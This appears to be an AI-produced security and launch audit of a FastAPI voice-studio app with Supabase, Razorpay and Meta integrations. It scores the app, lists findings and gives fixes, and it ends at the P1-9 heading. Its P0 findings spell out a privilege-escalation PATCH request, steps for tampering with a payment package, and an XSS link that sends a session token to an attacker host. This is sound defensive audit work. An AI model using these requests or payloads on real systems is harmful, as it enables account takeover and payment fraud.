# Mehfil Voice Studio — Full-Stack Security, Domain, Performance, Accessibility & Launch Audit Report

**Audit Date:** 2026-12-15  
**Repository / Architecture Observed:** Python **FastAPI** monolith ([main.py](main.py)) + Vanilla HTML/CSS/JS frontend ([static/index.html](static/index.html), [static/style.css](static/style.css), [static/app.js](static/app.js), [static/saas_studio.js](static/saas_studio.js), [static/script_studio.js](static/script_studio.js), [static/ime_keyboard.js](static/ime_keyboard.js)) + **Supabase Postgres (RLS + RPC)** ([supabase/schema.sql](supabase/schema.sql)) + **Cloudflare R2 SigV4** ([backend/services/r2_storage.py](backend/services/r2_storage.py)) + **Razorpay / Dodo Payments** ([backend/services/payments_service.py](backend/services/payments_service.py)) + **Meta Graph API v21.0** ([backend/services/instagram_service.py](backend/services/instagram_service.py)).  
> **Architecture Note:** Contrary to the audit prompt's Next.js/React framing, this codebase contains **no Next.js, TypeScript, React, or Node backend** — static analysis and verification were run against the actual Python/FastAPI + static vanilla frontend stack.

**Automated Verification Baseline Run (Read-Only):**
- Python bytecode compilation (`python -m compileall -q main.py backend scripts tests`): **Passed** (`exit 0`).
- Python test suite (`python -m unittest discover -s tests -p "test_*.py" -v`): **109 / 109 Passed** (`49.514s`, `0` skipped, `0` failed; test runtime mutations in `data/` reverted cleanly).
- Frontend JS syntax (`node --check` on all 4 JS files) & HTML/CSS contract (`verify_folio_ui.js`): **Passed** (`428` unique HTML IDs, `0` duplicates, `112` resolved handlers, balanced CSS braces).
- Secret scan across git-tracked source (`main.py`, `backend/`, `backend/services/`, `static/`): **Clean** (`0` hardcoded live keys; `.env*` excluded in `.gitignore`).
- Linter / typechecker (`ruff`, `flake8`, `mypy`, `pyrefly`, `eslint`, `tsc`): **None installed or enforced** in `.venv` or GitHub Actions CI ([.github/workflows/daily-talaffuz-train.yml](.github/workflows/daily-talaffuz-train.yml)).
- Live headless browser / Playwright rendering: **Not executed** (`playwright` absent in `.venv`, Chrome DevTools remote port unavailable); UI Contrast & Touch Targets were audited via CSS/HTML inspection + exact WCAG 2.1 luminance calculations.

---

## 1. Executive Scorecard

| Audit Pillar | Score | P0 (Critical) | P1 (High) | P2 (Medium) | P3 (Low) | Summary Posture |
|---|---:|---:|---:|---:|---:|---|
| **1. Security, Auth & SaaS Monetization** | **42 / 100** | 5 | 2 | 1 | 1 | Blocked by Supabase RLS self-upgrade, Razorpay package tampering, Meta XSS, open mutating endpoints |
| **2. Core Domain & Linguistic Guardrails** | **64 / 100** | 0 | 5 | 1 | 0 | Strong cleaner & lexicon; gaps in `assertNativeRecitationScript` script check, `MVSUMEM` shield, `daily_web_trainer` Urdu drop, `Kavya` neutral lock & Qafiya nuqta boundary |
| **3. Performance, Scalability & Resource Leaks** | **65 / 100** | 0 | 1 | 1 | 1 | Blocking sync network/FFmpeg I/O in `async def`, missing FFmpeg timeouts + `_tmp` leaks, auto Reel prewarm on every recite, Tailwind CDN + Vercel 60s timeout overflow |
| **4. Accessibility (WCAG 2.1 AA) & Responsive UX** | **64 / 100** | 0 | 1 | 1 | 1 | Strong script typography & IME focus preservation; dark emerald/red/slash-opacity contrast failures (`1.09–2.55:1`), `z-index` stacking traps, `39` unlabeled buttons, `<44px` hit targets |
| **5. Infrastructure, SEO & Launch Compliance** | **48 / 100** | 0 | 2 | 1 | 0 | Broken `/api/scripts/starter` drawer URL, missing CSP/HSTS headers, missing legal pages, Meta deletion callback & `robots.txt`/`sitemap.xml` |
| **Total** | **57 / 100** | **5** | **11** | **5** | **3** | **24 Total Findings** |

### **Overall Launch Readiness Verdict: `NO-GO`**
Public launch and real-money billing (`Razorpay` / `Dodo`) / Meta OAuth publishing **must stay disabled** until all **5 `P0` release blockers** (and Meta App Review / Legal / Broken Kalam Drawer `P1` blockers) are resolved and re-tested.

---

## 2. Critical & High Findings Register (`P0` & `P1`)

| ID | Sev | Pillar | Location (`file:line`) | Root Cause Summary |
|---|---|---|---|---|
| **P0-1** | `P0` | 1 | `supabase/schema.sql:252-256, 289` | `GRANT UPDATE ON public.profiles TO authenticated` lets any user self-set `plan='pro'`, `credits=999999` via PostgREST |
| **P0-2** | `P0` | 1 | `backend/services/payments_service.py:136-172`, `main.py:2434-2450` | Razorpay verification trusts client `package_id` without checking server Order `amount`/`notes` via Razorpay API |
| **P0-3** | `P0` | 1 | `main.py:2505-2533`, `static/saas_studio.js:7, 16-28` | Unescaped `error`/`error_description` in `/api/auth/meta/callback` triggers Reflected XSS + JWT theft from `localStorage` |
| **P0-4** | `P0` | 1 | `supabase/schema.sql:28, 259-263, 290`, `main.py:2592-2650` | Users can read/overwrite `social_accounts.access_token` directly via PostgREST; `/api/instagram/publish` accepts arbitrary client `media_url` |
| **P0-5** | `P0` | 1 | `main.py:622-708, 1186-1221, 1742-1855, 2015-2068, 2154-2180` | Voice upload (`25MB`), pronunciation memory/trainer/Jay CRUD & resets, and unwatermarked Reel export allow unauthenticated abuse |
| **P1-1** | `P1` | 5 | `static/app.js:7819, 7835`, `main.py:2684`, `static/saas_studio.js:11, 276` | Slide-over Kalam drawer fetches non-existent `/api/scripts/starter` (404) & `loadStarterKalamIntoStage` misses empty private cache |
| **P1-2** | `P1` | 1 | `backend/services/payments_service.py:221-281`, `supabase/schema.sql:58` | Dodo webhook skips timestamp replay checks, falls back to raw secret hex, & reuses `subscription_id` breaking month-2 renewals |
| **P1-3** | `P1` | 1 | `main.py:2170-2226, 2375-2418`, `backend/services/supabase_service.py:195-214` | Export/card failures do not refund deducted credits; unconfigured Supabase silently accepts any login password as demo account |
| **P1-4** | `P1` | 2 | `backend/tts_engine.py:814-915, 1456-1477, 1739`, `backend/voice_registry.py:278-284`, `backend/voice_cloner.py:140-163`, `backend/poetry_voice_trainer.py:472-474` | `Kavya` silent downgrade to `Swara` on serverless, neutral lock drift (enjambment coalescer, speed/pitch bias, `loudnorm`), & Female clones routed to Male `ur-IN-SalmanNeural` |
| **P1-5** | `P1` | 2 | `static/app.js:7556, 7888-7896` | `QAFYA_WORD_BANKS[0]` (`-आज़ / از`) includes un-dotted `"ाज"`, grouping `ताज` (`/dʒ/`) into `राज़` (`/z/`) |
| **P1-6** | `P1` | 3 | `main.py:667, 2293-2553`, `backend/reel_exporter.py:125-179`, `backend/voice_cloner.py:314-324, 599-612`, `backend/services/instagram_service.py:216-235`, `static/app.js:3846, 6604`, `vercel.json:5` | Sync HTTP/FFmpeg in `async def`; timeout-less FFmpeg + `_tmp` leaks on error; auto Reel prewarm on every recite; Meta polling (`70s+`) vs Vercel `60s` cap |
| **P1-7** | `P1` | 4 | `static/index.html:189, 197, 521, 633, 882-953, 1060, 1258, 1458`, `static/style.css:131, 1062, 1242-1398` | Dark slash-opacity/emerald/red contrast fails (`1.09–2.83:1`), `dastangoi-ivory` highlight fails (`2.90:1`), stacking traps on floating IME/popovers, `< 44px` hit targets |
| **P1-8** | `P1` | 5 | `main.py:124-145, 408-414` | Missing `/privacy`, `/terms`, `/refund-policy`, Meta `/api/auth/meta/data-deletion` callback, and all HTTP security headers (`CSP`, `HSTS`) |
| **P1-9** | `P1` | 2 | `backend/talaffuz_tutor.py:422-425, 540-608`, `backend/phonetic_trainer.py:931-992` | `assert_native_recitation_script` skips target-script check when `latin_ratio <= 0.05`, strips/mangles unshielded `[breath]`/`<sad>` tags, & `VEENA_URDU_DEVANAGARI_MAP` injects raw ASCII |
| **P1-10** | `P1` | 2 | `backend/contextual_transliterator.py:1158-1210`, `backend/services/script_converter.py:564, 581` | `MVSUMEM{idx}X` memory shield splits on digits & breaks memory protection; `script_converter` bypasses contextual Pass 1/2 for `"mixed"` scripts |
| **P1-11** | `P1` | 2 | `scripts/daily_web_trainer.py:66, 341-434, 614-621` | `daily_web_trainer` drops 100% of Urdu docs (`by_ur` unused), writes Devanagari into `"urdu"`, skips source consensus, & persists before eval without rollback |

---

### Detailed P0 Findings (Evidence + Exploit + Remediation)

#### **P0-1: Supabase PostgREST RLS Allows Unlimited Free Pro & Credit Self-Escalation**
- **Pillar:** 1 — Security, Auth & SaaS Monetization
- **Location:** `supabase/schema.sql:252-256, 289`; `backend/services/supabase_service.py:49-55`
- **Root Cause & Exploit Scenario:**  
  `main.py:435` / `supabase_service.py:49-55` exposes `SUPABASE_URL`, and `profiles` grants table-wide `UPDATE` to authenticated clients (`GRANT SELECT, UPDATE ON public.profiles TO authenticated`) guarded only by `USING (auth.uid() = id) WITH CHECK (auth.uid() = id)`. Because neither column-level privileges (`UPDATE (full_name)`) nor a `BEFORE UPDATE` trigger prevents modifications to `plan`, `credits`, or `pro_expires_at`, any registered free user can send a direct PostgREST `PATCH` request using their own JWT and the public project `anon` key:
  ```http
  PATCH https://<project>.supabase.co/rest/v1/profiles?id=eq.<own_user_id>
  apikey: <SUPABASE_ANON_KEY>
  Authorization: Bearer <own_user_jwt>
  {"plan": "pro", "credits": 999999, "pro_expires_at": "2099-01-01T00:00:00Z"}
  ```
- **Business Impact:** Complete bypass of Razorpay/Dodo monetization; unlimited watermark-free exports and Instagram publishes at $0 revenue.
- **Exact Fix (`supabase/schema.sql`):**
  ```sql
  REVOKE UPDATE ON public.profiles FROM authenticated;
  GRANT UPDATE (full_name) ON public.profiles TO authenticated;

  CREATE OR REPLACE FUNCTION public.guard_profile_billing_columns()
  RETURNS TRIGGER LANGUAGE plpgsql SET search_path = public AS $$
  BEGIN
      IF current_user IN ('authenticated', 'anon') THEN
          NEW.plan := OLD.plan;
          NEW.credits := OLD.credits;
          NEW.pro_expires_at := OLD.pro_expires_at;
      END IF;
      RETURN NEW;
  END;
  $$;

  DROP TRIGGER IF EXISTS trg_guard_profile_billing ON public.profiles;
  CREATE TRIGGER trg_guard_profile_billing
      BEFORE UPDATE ON public.profiles
      FOR EACH ROW EXECUTE FUNCTION public.guard_profile_billing_columns();
  ```

#### **P0-2: Razorpay Payment Package Elevation Exploit (`₹99` -> Creator Pro `₹399` + 50 Credits)**
- **Pillar:** 1 — Security, Auth & SaaS Monetization
- **Location:** `backend/services/payments_service.py:136-172`; `main.py:2434-2450`
- **Root Cause & Exploit Scenario:**  
  Razorpay's checkout signature `HMAC_SHA256(secret, f"{order_id}|{payment_id}")` binds only `order_id` and `payment_id` — **never** `package_id` or `amount`. In `verify_and_credit_razorpay()`, `package_id` is taken directly from the client request (`req.package_id`) without fetching the authoritative Order (`GET /v1/orders/{razorpay_order_id}`) or Payment (`GET /v1/payments/{razorpay_payment_id}`) from Razorpay's API.  
  1. Attacker calls `POST /api/payments/razorpay/order` with `package_id="credits_10_inr"` and completes a genuine **₹99** UPI payment.
  2. Attacker intercepts the client call to `POST /api/payments/razorpay/verify` and mutates `package_id` to `"pro_inr"` while keeping the genuine ₹99 `order_id`, `payment_id`, and `signature`.
  3. Signature check passes (`L158`), and `apply_payment_credit` grants `plan="pro"` + `50` credits (`₹399` value) for `₹99`.
- **Business Impact:** Direct financial fraud on every INR upgrade; fraudulent ledger entries (`amount_paid=399.0` recorded while only ₹99 settled).
- **Exact Fix (`backend/services/payments_service.py`):**
  ```python
  order_resp = requests.get(
      f"https://api.razorpay.com/v1/orders/{razorpay_order_id}",
      auth=(_env("RAZORPAY_KEY_ID"), secret),
      timeout=12,
  )
  order_data = order_resp.json() if order_resp.content else {}
  if order_resp.status_code >= 400 or order_data.get("id") != razorpay_order_id:
      raise ValueError("Unable to verify Razorpay order.")
  notes = order_data.get("notes") or {}
  server_pkg_id = str(notes.get("package_id") or "")
  if notes.get("user_id") != user_id or server_pkg_id not in PRICING_CATALOG:
      raise ValueError("Razorpay order ownership or package mismatch.")
  pkg = PRICING_CATALOG[server_pkg_id]
  if int(order_data.get("amount_paid") or 0) < pkg["amount_minor"] and order_data.get("status") != "paid":
      pay_resp = requests.get(
          f"https://api.razorpay.com/v1/payments/{razorpay_payment_id}",
          auth=(_env("RAZORPAY_KEY_ID"), secret),
          timeout=12,
      )
      pay_data = pay_resp.json() if pay_resp.content else {}
      if pay_resp.status_code >= 400 or int(pay_data.get("amount") or 0) != pkg["amount_minor"] or not pay_data.get("captured"):
          raise ValueError("Razorpay payment amount mismatch or not captured.")
  ```

#### **P0-3: Reflected XSS & Wildcard `postMessage("*")` on `/api/auth/meta/callback`**
- **Pillar:** 1 — Security, Auth & SaaS Monetization
- **Location:** `main.py:2505-2533`; `static/saas_studio.js:7, 16-28`
- **Root Cause & Exploit Scenario:**  
  `api_meta_callback` reflects unvalidated query parameters `error` and `error_description` straight into an `HTMLResponse` string (`main.py:2516`) with zero escaping (`html.escape` absent). Similarly, `L2530-2531` embeds `ig_handle` into HTML + inline JS and calls `window.opener.postMessage(..., '*')`. Because `static/saas_studio.js:7, 18` stores Supabase Bearer JWTs in `localStorage` (`mehfil_supabase_access_token`), an attacker can craft a link:
  ```text
  https://mehfilvoicestudio.com/api/auth/meta/callback?error=x&error_description=<img%20src=x%20onerror=fetch('https://attacker.tld/c?'+encodeURIComponent(localStorage.getItem('mehfil_supabase_access_token')))>
  ```
- **Business Impact:** Full account takeover of any signed-in creator, theft of credits, and unauthorized posting to connected Instagram/Facebook pages.
- **Exact Fix (`main.py`):**
  ```python
  import html as _html, json as _json
  # On error:
  safe_err = _html.escape(str(error_description or error))
  return HTMLResponse(
      f"<h2>Meta Connection Cancelled</h2><p>{safe_err}</p>"
      "<script>if(window.opener){window.opener.postMessage({type:'mehfil_meta_error',error:'cancelled'},window.location.origin);setTimeout(()=>window.close(),1200);}</script>",
      status_code=400,
  )
  # On success:
  safe_handle_html = _html.escape(str(ig_handle))
  safe_payload_js = _json.dumps({"type": "mehfil_meta_connected", "ig_username": str(ig_handle)})
  # postMessage(payload, window.location.origin)
  ```

#### **P0-4: Client-Accessible Plaintext Meta `access_token` in RLS & Arbitrary `media_url` Publish Bypass**
- **Pillar:** 1 — Security, Auth & SaaS Monetization
- **Location:** `supabase/schema.sql:28, 259-263, 290`; `main.py:2592-2650`
- **Root Cause & Exploit Scenario:**  
  1. `social_accounts` stores Meta long-lived page/user `access_token` in plaintext (`schema.sql:28`) while granting `GRANT SELECT, INSERT, UPDATE, DELETE ON public.social_accounts TO authenticated` with `FOR ALL USING (auth.uid() = user_id)`. Combined with XSS (`P0-3`) or user querying PostgREST directly with `SUPABASE_ANON_KEY` + their JWT, users can dump raw Meta OAuth tokens (`access_token`) or overwrite rows.
  2. `POST /api/instagram/publish` (`main.py:2592`) accepts any client-supplied `req.media_url` (`https://...`), skipping server rendering, Cloudflare R2 staging, and `apply_watermark` branding while causing Meta Graph API (`instagram_service.py:305-313`) to ingest arbitrary third-party URLs.
- **Business Impact:** Leakage of long-lived Meta Business credentials, unauthorized third-party media ingestion/SSRF via Meta fetch, and watermark circumvention.
- **Exact Fix (`supabase/schema.sql`, `main.py`, `backend/services/`):**
  ```sql
  -- Restrict authenticated users from reading/mutating raw access_token directly via PostgREST:
  REVOKE ALL ON public.social_accounts FROM authenticated;
  REVOKE ALL ON public.posts FROM authenticated;
  -- Serve sanitized metadata strictly through FastAPI (/api/social-accounts, /api/posts) using service_role.
  ```
  And in `main.py:2592-2640`: reject `req.media_url` unless it strictly starts with `_env("R2_PUBLIC_URL").rstrip("/") + "/"`, and encrypt `access_token` using Fernet/AES-GCM with a server secret before storing in Supabase.

#### **P0-5: Unauthenticated Write/Delete/Upload Endpoints & Unwatermarked Anonymous Reel Exports**
- **Pillar:** 1 — Security, Auth & SaaS Monetization
- **Location:** `main.py:622-708` (`/api/voices/upload`), `1186-1221` (`/api/voice/teach-word`, `/api/phonetics/train` `POST`/`DELETE`), `1742-1855` (`/api/training/capture-correction`, `/api/training/run-daily`, `/api/phonetics/memory` CRUD), `2015-2068` (`/api/jay/*`, `/api/jay/reset`), `2154-2180` (`/api/export/reel`)
- **Root Cause & Exploit Scenario:**  
  1. None of the voice upload (`25 MB` audio + FFmpeg + `manifest.json` write), phonetic dictionary delete/train, self-training, or `/api/jay/reset` routes call `_resolve_studio_user`. Additionally, `main.py:662` sets `manifest_id = "arjun-clipchamp" if "arjun" in slug else slug`, even though `reserved` (`L647`) only checks exact `"arjun"` — so an unauthenticated `POST /api/voices/upload` with `voice_name="arjun_test"` overwrites the global built-in `arjun-clipchamp` voice entry!
  2. `POST /api/export/reel` (`L2155, 2179`) sets `enforce_auth = bool(req.consume_credit or req.upload_to_r2)` and `apply_watermark = (not is_pro) and (not credit_spent) and bool(req.upload_to_r2 or has_auth_hdr or req.consume_credit)`. An unauthenticated visitor sending `{consume_credit: false, upload_to_r2: false}` gets unlimited server-rendered `1080x1920` `.mp4` Reels with **zero auth and zero watermark**.
- **Business Impact:** Global data/pronunciation corpus poisoning across all users (`pronunciation_memory.json`, `learned_context_ngrams.json`), storage/CPU DoS via `25 MB` uploads, and free unwatermarked HD video export abuse.
- **Exact Fix (`main.py`):**
  ```python
  # 1. Require admin/authenticated user on destructive/shared corpus/upload routes (e.g. Depends/admin role check on /api/voices/upload, /api/training/run-daily, /api/jay/reset, DELETE /api/phonetics/*).
  # 2. Fix Arjun overwrite guard in main.py:662: never alias arbitrary slugs onto built-in IDs.
  # 3. Force watermark when free or unauthenticated in /api/export/reel (main.py:2179):
  apply_watermark = (not is_pro) and (not credit_spent)
  ```

---

### Detailed P1 Findings

#### **P1-1: Broken Starter Mehfil Slide-Over Drawer Fetch (`/api/scripts/starter` 404 & Cache Scope Bug)**
- **Pillar:** 5 — Infrastructure, SEO, Reliability & Launch Compliance
- **Location:** `static/app.js:7819, 7835`; `main.py:2684`; `static/saas_studio.js:11, 237, 276`
- **Root Cause:** `renderDrawerKalamScripts()` fetches `"/api/scripts/starter"`, whereas `main.py:2684` exposes `GET /api/content/starter-scripts`. Even if the URL matched, clicking `Load on Folio →` calls `loadStarterKalamIntoStage(s.id)`, which searches `starterScriptsCache` inside `saas_studio.js` — still `null` unless `openStarterKalamDialog()` had already been opened.
- **Impact:** The new right-edge rail `📜` Starter Mehfil drawer fails with `"Could not load starter scripts."`.
- **Exact Fix:** Point `static/app.js:7819` to `/api/content/starter-scripts` and have `renderDrawerKalamScripts()` / `loadStarterKalamIntoStage()` share a single cached array on `window` or call a helper exported from `saas_studio.js`.

#### **P1-2: Dodo Webhook Timestamp Replay Window, Raw Hex Fallback & Month-2 Subscription Lockout**
- **Pillar:** 1 — Security, Auth & SaaS Monetization
- **Location:** `backend/services/payments_service.py:221-281`; `supabase/schema.sql:58`
- **Root Cause:**
  1. `verify_dodo_webhook_signature` ignores `webhook-timestamp` replay freshness (Standard Webhooks requires validating delta `<= 300s`), and `L240-241` falls back to hex HMAC over raw bytes even when `webhook-id`/`webhook-timestamp` headers were provided with a `whsec_` key.
  2. `L264-270` computes `payment_id = str(data.get("payment_id") or data.get("subscription_id") or ...)`. On `subscription.renewed`, if `payment_id` is absent, month 2 reuses month 1's `subscription_id`, colliding with `transactions.gateway_payment_id UNIQUE` and silently skipping renewal credits (`already_processed=True`). Also `L263` falls back unknown `package_id` to `credits_10_usd` instead of rejecting.
- **Impact:** Paid monthly Pro renewals can fail to extend `pro_expires_at` / `+50` credits; forged or mis-mapped package IDs silently credit accounts.
- **Exact Fix:** Reject stale timestamps (`abs(now - int(timestamp)) > 300`), remove the `expected_hex` fallback when Standard Webhooks headers are present, reject unknown `package_id`, and compose renewal idempotency keys using `f"{subscription_id}:{billing_cycle_or_invoice_id}"` or `headers.get("webhook-id")` when `payment_id` is absent.

#### **P1-3: Non-Refunded Credit Deduction on Export Failures & Permissive Unconfigured Login Fallback**
- **Pillar:** 1 — Security, Auth & SaaS Monetization
- **Location:** `main.py:2170-2226` (`/api/export/reel`), `main.py:2375-2418` (`/api/media/stage-card`); `backend/services/supabase_service.py:195-214, 245-273`
- **Root Cause:**
  1. Unlike `/api/instagram/publish` (`main.py:2656`), `/api/export/reel` and `/api/media/stage-card` deduct `1` credit *before* FFmpeg encoding or R2 `PUT` and never refund the credit if rendering/R2 fails.
  2. When `is_supabase_configured()` evaluates `False` (e.g., partial env var missing on deployment), `login_with_email` (`supabase_service.py:195-214`) logs *any* email/password into `_DEFAULT_LOCAL_USER_ID`, and `POST /api/wallet/demo-plan` (`main.py:2342`) allows upgrading `plan` to `"pro"` with unlimited credits.
- **Impact:** Paying users lose credits on transient FFmpeg/R2 failures; accidental env misconfiguration silently disables all auth and billing.
- **Exact Fix:** Wrap export/staging after `deduct_credit` in `try/except` with refund logic, and require explicit `ALLOW_LOCAL_HYBRID_DEV=1` (false in Vercel/production) before enabling local unverified auth fallback or `/api/wallet/demo-plan`.

#### **P1-4: `Kavya` Baseline Downgraded on Serverless, Neutral Lock Drift & Clone Gender Mismatch**
- **Pillar:** 2 — Core Domain & Linguistic Guardrails
- **Location:** `backend/tts_engine.py:814-915, 1456-1477, 1739`; `backend/voice_registry.py:278-284`; `backend/voice_cloner.py:140-163`; `backend/poetry_voice_trainer.py:472-474`; `main.py:889-906`; `requirements.txt:1-14`
- **Root Cause:**
  1. `requirements.txt` contains zero `llama_cpp` or `snac` packages. On serverless deployments `is_local_indic_tts_available()` returns `False`, routing locked `veena-kavya` into `resolve_local_indic_cloud_fallback()` (`hi-IN-SwaraNeural` at `voice_registry.py:279`).
  2. Even when `Kavya` runs in `neutral`, `_coalesce_local_enjambed_couplets()` (`tts_engine.py:825-828`) mutates her phrase units, `main.py:889-906` defaults `flow_director_enabled=True`, `tts_engine.py:901-909` adds `prof_speed_bias` + `extra_line_pitch`, `tts_engine.py:1739` unconditionally applies `loudnorm_speech_to_lufs`, and `poetry_voice_trainer.py:472-474` leaves unreachable dead code referencing undefined `text`.
  3. `voice_cloner.py:140-163` (`resolve_clone_cloud_fallback_profile`) unconditionally sets `CLONE_NON_MADHUR_CLOUD_ACTOR = "ur-IN-SalmanNeural"` even when cloned voice metadata has `gender="Female"`.
- **Impact:** Production serverless deploys violate Kavya baseline lock (serve Swara instead of Kavya), `neutral` baseline audio drifts via flow/speed/loudnorm hooks, and Female custom clones speak with a Male baritone offline.
- **Exact Fix:** Connect a dedicated Veena/Kavya GPU worker (`VEENA_WORKER_URL`) for serverless deploys; exclude `is_kavya_persona(...)` at `neutral` from `_coalesce_local_enjambed_couplets`, Flow Director defaults, `prof_speed_bias`/`extra_line_pitch`, and `loudnorm_speech_to_lufs` (and remove dead lines `poetry_voice_trainer.py:472-474`); make `resolve_clone_cloud_fallback_profile()` pick `ur-IN-GulNeural` (`female`) vs `ur-IN-SalmanNeural` (`male`).

#### **P1-5: Qafiya Matcher Violates Nuqta Boundary (`"ाज"` Matches `"ताज"` into `-आज़` Bank)**
- **Pillar:** 2 — Core Domain & Linguistic Guardrails
- **Location:** `static/app.js:7556, 7888-7896`
- **Root Cause:** `QAFYA_WORD_BANKS[0]` (`-आज़ / از (Aaz)`) configures `suffixesHi: ["आज़", "ाज़", "ाज"]`. Because `"ाज"` lacks *nuqta* (`\u093c`), words ending in hard palatal `ज` (`/dʒ/`, e.g., `ताज`, `आज`, `समाज`) match into the uvular/alveolar fricative `-आज़` (`/z/`, e.g., `राज़`, `आवाज़`, `अंदाज़`) Qafiya group.
- **Impact:** Breaks classical Hindustani *qafiya* purity (*aib-e-qafiya*) right in the Foil Qafiya bar and Slide-Over Qafiya Studio.
- **Exact Fix (`static/app.js:7556`):**
  ```js
  {
    key: "aaz",
    label: "-आज़ / از (Aaz)",
    suffixesHi: ["आज़", "ाज़", "आज़ें", "ाज़ें"], // Remove un-dotted "ाज"; give "-आज" its own separate bank if desired.
    suffixesUr: ["از"],
    ...
  }
  ```

#### **P1-6: Sync HTTP/FFmpeg in `async def`, Timeout-less FFmpeg/`_tmp` Leaks, Auto Reel Prewarm & Vercel `60s` Timeout**
- **Pillar:** 3 — Performance, Scalability & Resource Leaks
- **Location:** `main.py:667, 2293-2553`; `backend/reel_exporter.py:125-179`; `backend/voice_cloner.py:314-324, 599-612`; `backend/tts_engine.py:140-171`; `backend/services/instagram_service.py:216-235`; `static/app.js:3846, 6604-6691`; `vercel.json:5`
- **Root Cause:**
  1. `api_auth_signup`, `api_auth_login`, `api_get_wallet`, `api_razorpay_order`, `api_razorpay_verify`, `api_dodo_checkout`, `api_dodo_webhook`, `api_meta_callback`, `api_upload_custom_voice` (`scan_and_condition_voices` FFmpeg at `L667`), and `synthesize_phrase_azure_tts` execute synchronously on FastAPI's `async def` event loop thread, stalling concurrent requests.
  2. `voice_cloner.py:314-324` (`_cond_dry_{slug}.wav`), `voice_cloner.py:599-612` (`_tmp_{v_id}.wav`), and `reel_exporter.py:125-129` (`_tmp_reel_frame_*.png` written before `try:`) can leak temp WAV/PNG files on FFmpeg/model errors; `tts_engine.py:140, 170`, `reel_exporter.py:174`, `emotion_engine.py:1407`, and `voice_cloner.py:264-621` invoke `ffmpeg` with **no `timeout=`**.
  3. `static/app.js:3846, 6604-6691` triggers `prewarmMasterDownloads` -> `_ensureReelExported()` (`POST /api/export/reel`) unconditionally after every Master recitation even if no Reel is exported, doubling CPU load.
  4. `vercel.json:5` caps function duration at `60s`, while `/api/instagram/publish` performs synchronous FFmpeg `.mp4` render + R2 `PUT` (up to `45s` timeout) + `_poll_container_until_finished()` (`delays = [2,3,5,8,10,12,15,15]`, up to `55s–70s` sleep + `8 × 15s` request timeouts).
- **Impact:** Event-loop stalls under concurrent users, `/tmp` exhaustion / hung FFmpeg workers, wasted Reel CPU per recitation, and `504 GATEWAY_TIMEOUT` on Vercel Reels publishing.
- **Exact Fix:** Wrap blocking I/O / FFmpeg helpers with `await asyncio.to_thread(...)`, enforce explicit `timeout=` on every `subprocess.run`/`Popen`, place all `_tmp_*` creations/cleanups inside `try...finally`, make Reel export strictly on-demand (remove automatic `prewarmMasterDownloads` Reel rendering), and split Instagram container polling into fast create (`status="processing"`) + status poll (`GET /api/instagram/publish/{creation_id}/status`).

#### **P1-7: WCAG 2.1 AA Contrast Failures Across Dark Themes / `dastangoi-ivory`, Z-Index Traps & Mobile `< 44px` Targets**
- **Pillar:** 4 — Accessibility (WCAG 2.1 AA), Cross-Script Typography & Responsive UX
- **Location:** `static/index.html:189, 197, 353, 521, 633, 833, 882-953, 1060, 1258, 1458`; `static/style.css:131, 1062, 1129, 1242-1398`
- **Root Cause (Computed Contrast Math & Stacking Traps):**
  1. `static/style.css:1242-1337` omits dark-theme overrides for Tailwind slash-opacity backgrounds (`bg-[#FAF6EE]/65` on `#modalLyricsBox` at `L1258`, `bg-[#F2E8DA]/80` on `#urduTutorWordTip` at `L1458`), emerald (`text-emerald-800` / `text-emerald-900`), and red (`text-red-700`–`text-red-900`) utilities, and `.phonetic-option-row:hover` (`style.css:1395-1398`) hardcodes `#FCF9F2`:
     - `.phonetic-option-row:hover` light text on `#FCF9F2` = **`1.09:1`** (`shab`) / **`1.07:1`** (`noor`); `#urduTutorWordTip` = **`1.61:1`**; `#modalLyricsBox` = **`2.10:1`**.
     - `text-emerald-800` (`#065F46`) on `#101422` = **`2.39:1`**, on `#0C221D` = **`2.17:1`** (`text-emerald-900`: **`1.89:1`** / **`1.71:1`**); `text-red-700` on `#181E32` = **`2.55:1`** (FAIL `< 4.5:1`).
  2. In `dastangoi-ivory` (`static/style.css:131`), `--studio-highlight: #B47B3E` on `#FCF9F2` = **`3.42:1`** and on `#EFE6D6` = **`2.90:1`** (`10px` `autoDuckToggle` label at `index.html:833` — FAIL `< 4.5:1`).
  3. **Stacking-Context Traps & Hit Targets:** `.folio-frame` (`backdrop-filter: blur(22px)`, `style.css:1062-1065`) inside `<main>` (`z-10`) traps `.ime-dock.is-floating` (`z-95`) underneath `#broadcastDeckWrapper` (`z-30`) and `<header>` (`z-40`); `#broadcastDeckWrapper` (`z-30`) similarly clips `.deck-popover` (`z-45`) behind `<header>`; `#miniPlayerDock` (`index.html:1060`) lacks `fixed` positioning. On mobile/coarse pointers (`style.css:1365`), `#sampleBtn`, `#generateBtn`, `#dockExportQuickBtn` (`38px`), `#headerSettingsMenuBtn` (`32px`/`38px`), and rail/audition buttons fall below `44px`.
- **Impact:** Unreadable badges/tooltips/modal lyrics on dark themes, clipped floating IME/popovers, and suboptimal mobile tap ergonomics.
- **Exact Fix (`static/style.css` & `static/index.html`):** Add dark overrides for slash-opacity parchment backgrounds, `.phonetic-option-row:hover`, emerald, and red utility classes; darken `dastangoi-ivory` `--studio-highlight` to `#8C531E` (`> 5.4:1`); portal/move `#mainImeDock.is-floating` and `.deck-popover` outside `z-10`/`z-30` stacking contexts; make `#miniPlayerDock` `fixed` above the deck; enforce `min-block-size: 44px; min-inline-size: 44px;` across mobile action & header buttons.

#### **P1-8: Missing Meta App Review / Payment Legal Endpoints & Zero HTTP Security Headers**
- **Pillar:** 5 — Infrastructure, SEO, Reliability & Launch Compliance
- **Location:** `main.py:124-145, 408-414` (Verified absent across repo)
- **Root Cause:** No `/privacy`, `/terms`, `/refund-policy` routes/pages and no Meta Data Deletion Callback (`POST /api/auth/meta/data-deletion` parsing Meta's `signed_request` and returning `{url, confirmation_code}`) exist in the codebase. Additionally, FastAPI responses emit zero HTTP security headers (`Content-Security-Policy`, `Strict-Transport-Security`, `X-Content-Type-Options: nosniff`, `Referrer-Policy`, `Permissions-Policy`, `X-Frame-Options`).
- **Impact:** Meta App Review (`instagram_content_publish`) and live Razorpay/Dodo merchant KYC reject apps lacking accessible Terms, Privacy, Refund policies, and Meta deletion webhook; site lacks clickjacking & MIME-sniffing protection.
- **Exact Fix (`main.py` & `static/`):** Add static/rendered `/privacy`, `/terms`, `/refund-policy`, implement `POST /api/auth/meta/data-deletion` with HMAC `signed_request` verification, and attach a security headers middleware in `main.py`.

#### **P1-9: `assertNativeRecitationScript` Wrong-Script Pass-Through, Markup Mangling & Mixed ASCII Lexicon Entries**
- **Pillar:** 2 — Core Domain & Linguistic Guardrails
- **Location:** `backend/talaffuz_tutor.py:422-425, 540-608`; `backend/phonetic_trainer.py:931-992`
